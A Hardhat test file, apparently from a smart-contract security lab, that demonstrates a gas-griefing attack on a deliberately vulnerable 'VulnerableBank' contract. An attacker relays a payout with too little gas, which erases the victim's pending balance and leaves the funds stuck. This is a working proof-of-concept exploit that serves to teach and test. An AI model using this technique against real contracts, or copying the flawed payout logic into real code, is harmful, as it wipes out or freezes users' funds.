const { expect } = require("chai");
const { ethers } = require("hardhat");

describe("Gas griefing attack on VulnerableBank", function () {
  it("lets a griefer erase a scheduled payout by starving it of gas", async function () {
    const [owner, attacker] = await ethers.getSigners();

    const Bank = await ethers.getContractFactory("VulnerableBank");
    const bank = await Bank.deploy();
    await bank.waitForDeployment();

    const Victim = await ethers.getContractFactory("ExpensiveReceiver");
    const victim = await Victim.deploy();
    await victim.waitForDeployment();
    const victimAddress = await victim.getAddress();

    // Owner schedules a payout for the victim
    await bank.connect(owner).schedulePayout(victimAddress, { value: ethers.parseEther("1") });
    console.log("Pending payout before attack:", ethers.formatEther(await bank.pendingPayouts(victimAddress)), "ETH");

    // Attacker relays the payout but forwards only a small, fixed gas stipend -
    // not enough for the victim's expensive receive() to finish
    await bank.connect(attacker).relayPayout(victimAddress, { gasLimit: 100000 });

    console.log("Pending payout after attack: ", ethers.formatEther(await bank.pendingPayouts(victimAddress)), "ETH");
    console.log("Victim contract balance:     ", ethers.formatEther(await ethers.provider.getBalance(victimAddress)), "ETH");
    console.log("Bank balance (funds stuck):  ", ethers.formatEther(await bank.getBalance()), "ETH");

    expect(await bank.pendingPayouts(victimAddress)).to.equal(0n);
    expect(await ethers.provider.getBalance(victimAddress)).to.equal(0n);
  });
});